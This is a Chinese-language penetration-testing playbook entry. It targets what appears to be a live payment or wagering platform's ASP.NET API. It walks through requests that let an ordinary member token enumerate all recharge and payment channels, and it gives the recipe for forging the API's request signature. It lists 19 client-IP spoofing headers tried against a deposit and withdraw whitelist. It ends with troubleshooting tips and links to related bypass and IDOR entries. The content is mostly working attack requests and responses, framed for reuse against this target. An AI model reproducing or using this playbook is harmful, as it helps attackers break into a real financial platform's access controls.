# comprehensive-next-api /api/common/WalletCounter/PaymentEnum 仅校验登录态：普通会员读取全平台充值/支付渠道字典

## 适用条件
- 目标为 comprehensive-next-api 系（Nuxt3 H5 + ASP.NET Core WebAPI，`/api` 前缀）。API 域名取主站 `check.json` 解出的 `apiUrls`（多节点通常同后端）。
- 只需一枚**自助注册的普通会员 JWT**：scope 仅 `apis.chat|apis.client|apis.player|apis.public|offline_access`，无 `apis.agent`、无任何 admin 角色即可。
- 请求签名头（登录态口径，实现见 kb#510）：`X-Request-Sign: 1` + `x-ts`（毫秒）+ `x-nonce`（uuid）+ `x-signature`。
  - `key = SHA256("comprehensive-next-api-request:" + Authorization 原值)`（Authorization 原值含 `Bearer ` 前缀）。
  - 待签串：`TS=<ts>\nnonce=<nonce>\nmessageHash=<sha256(body)>\nbodyHash=<sha256(body)>`，HMAC-SHA256 后 base64url。
- **必须直连**：`curl -sk --noproxy '*'`（或 `requests(trust_env=False)`）。本机/平台代理会造成 TLS 假象与 000/403/502 假阴性。
- 所有请求带 `Origin` / `Referer` = 主站真实域名。

## 复现（顺序执行，判定"需要登录"与"需要权限"必须分开）
### ① 匿名基线
```http
GET /api/common/WalletCounter/PaymentEnum HTTP/2
Host: <API_HOST>
Origin: https://<MAIN_SITE>
Referer: https://<MAIN_SITE>/
（无 Authorization）
```
→ 期望 `HTTP/2 401`，`content-length: 0`，`www-authenticate: Bearer`。只证明接口存在且需要登录，**不能**据此判断无漏洞。

### ② 普通会员主判据
```http
GET /api/common/WalletCounter/PaymentEnum HTTP/2
Host: <API_HOST>
Authorization: Bearer <member JWT>
Origin: https://<MAIN_SITE>
Referer: https://<MAIN_SITE>/
X-Request-Sign: 1
x-ts: <毫秒>
x-nonce: <uuid>
x-signature: <b64url(HMAC-SHA256(sha256("comprehensive-next-api-request:"+Authorization), "TS=..\nnonce=..\nmessageHash=..\nbodyHash=.."))>
```
→ 期望 `HTTP/2 200`，`content-type: application/json`，约 3.1KB：
```json
{"refreshTime":1794334088,"isSuccess":true,"errorCode":10000,"message":"",
 "data":[
  {"tradeType":1,"tradeTypeName":"银行卡","iconUrl":"https://<第三方收银域>/pay/<日期>/<长数字>"},
  {"tradeType":2,"tradeTypeName":"微信"},
  {"tradeType":3,"tradeTypeName":"支付宝","iconUrl":"https://<第三方收银域>/pay/<日期>/<长数字>"},
  {"tradeType":4,"tradeTypeName":"QQ钱包"},
  {"tradeType":5,"tradeTypeName":"数字人民币"},
  {"tradeType":6,"tradeTypeName":"68C"},
  {"tradeType":7,"tradeTypeName":"USDT"},
  {"tradeType":20,"tradeTypeName":"K豆钱包"},
  ... 三方钱包 tradeType 21~40 ...,
  {"tradeType":40,"tradeTypeName":"HDPAY钱包"}]}
```
判据：`data` 为 20~30 条渠道对象，`tradeType` 呈 1~40 稀疏编号，含 `tradeTypeName`，部分条目带 `iconUrl`（第三方收银资源域 + `/pay/<YYYY-MM-DD>/<长数字>` 或 `/zj-prod-pay/<YYYY-MM-DD>/<长数字>` 批次路径）。即任意零成本会员可拉全平台充值/支付渠道字典。

### ③ 角色收敛对照（核心判据）
用 `agentToken`（scope=`apis.agent`）发同一请求 → `200`，且与 member 响应**逐字节一致**（同 content-length）。
→ 说明该族只判登录、不区分 agent/member，属**权限模型缺失**，不是某个特定身份的特权。

### ④ 同族其他读面（同一 member token）
```http
GET  /api/common/WalletCounter/GetProcessStatic      → 200，data:0
GET  /api/common/WalletCounter/PaymentIntegration   → 200，data:{"list":null}
POST /api/common/WalletCounter/PaymentList          → 200，data:[]（空数组）
Content-Type: application/json
{}
```
上述三条匿名访问均 → `401` / 0B。`PaymentList` 用第二个自有账号复测仍为 `data:[]`，未回吐他人支付单 → **无横向泄露**。

### ⑤ 路由真实性 / 方法判别
```http
GET  /api/common/WalletCounter/Deposit/CreateOrder   → 405，0B（路由存在，方法不符）
POST /api/common/WalletCounter/NopeZZZ99  {}         → 404，0B（假 controller，可区分）
```
先拿到这两个对照，才能把后面的 400 判为"业务拒绝"而不是"路由不存在"。

## 写面判活与边界（阴性结论，避免重复踩）
- `POST /api/common/WalletCounter/Deposit/CreateOrder` body `{}` → 三身份（member / agent / 匿名）全部 `HTTP/2 400`，64B：
  `{"code":99999,"msg":"ip is not allow","data":"","success":false}`
- `Withdraw/CreateOrder`、`Bind`、`BindVerify`、`QueryBalance` 四条响应与上述**逐字节相同**。
- 19 种客户端 IP 头变体全部零差异：`X-Forwarded-For`（单值/逗号列表）、`X-Real-IP`、`True-Client-IP`、`Forwarded: for=127.0.0.1`、`X-Client-IP`、`X-Originating-IP`、`Proxy-Client-IP`、`WL-Proxy-Client-IP`、`HTTP_CLIENT_IP`、`HTTP_X_FORWARDED_FOR`、`X-Original-Forwarded-For`、`Ali-Cdn-Real-Ip`、`Cdn-Src-Ip`、`X-Edge-IP`、`X-Cluster-Client-IP`、`CF-Connecting-IP`、`X-Forwarded-Host`、`X-Real-Forwarded-For`。
  → **客户端头无法伪造服务端出口 IP 白名单**，不要在这一点上反复试。
- 该 64B 响应体（`code/msg/data/success`）与网关统一信封（`refreshTime/isSuccess/errorCode/message/location/data`）不同，且响应头仍由网关下发（`x-req-id`、`access-control-allow-origin` 回显我方 Origin）→ 判定为**下游钱包中心按服务端出口 IP 拒绝**，不是网关鉴权拦截。
- 链路旁证：`GET /api/common/WalletCounter/JumpToDeposit`（member token）→ `200`，约 600B，`data` 为
  `https://<钱包中心>/counter/deposit?mchId=..&srcMemberId=..&accessToken=..&walletMemberId=..&jumpType=..&checkPhone=..`
  → 网关→钱包中心的凭据链正常，仅"下单"这一动作被 IP 名单挡下。

## 影响与用途
- **已坐实**：普通会员可无成本枚举平台全部充值/支付渠道的类型名与第三方收银资源路径（含最新批次日期）。`tradeType` 编号即下单渠道枚举域，是构造支付请求、定位收银页与做收银页指纹的直接输入。
- **未坐实/边界**：本接口不含 `channelId`/费率/限额（这部分在 `/api/Rec/EnterPrise/Recharge/GetWay`，见 kb#556）；未据此构造任何支付请求，也未访问第三方收银域。
- 定级 **medium**：纯配置泄露，无资金动作、无他人数据、无写入。

## 常见失败原因
1. 未加 `--noproxy '*'` / 走了本机或平台代理 → TLS 假象、000/403/502，最常见假阴性。
2. 缺 `Origin`/`Referer` → `400 域名信息异常`。
3. 缺签名或 `x-ts` 漂移 → `401 Missing API request signature`；`key` 必须用 Authorization 原值（含 `Bearer `）。
4. 打主站前端域而非 api_domain → SPA 404/HTML 假阴性；换节点也可能 401/404。
5. `PaymentList` 用 GET 或缺 `Content-Type: application/json` → 405/400，必须 `POST` + JSON `{}`。
6. 把匿名 `401` 直接当成"无漏洞"：主判据是**普通会员 200 且与 agent token 响应逐字节一致**。

## 关联
- kb#510：comprehensive-next-api 请求签名伪造（本族身份通道前置）。
- kb#524：匿名注册绕过（取普通会员 JWT 的零成本路径）。
- kb#556：`/Rec/EnterPrise/Recharge/GetWay` 更严重的充值运营配置（含 channelId/费率/限额/收银 URL），与本条互补。
- kb#579：同族 `/api/Rec/Transaction/*` IDOR（证明该网关读面普遍缺归属/角色校验）。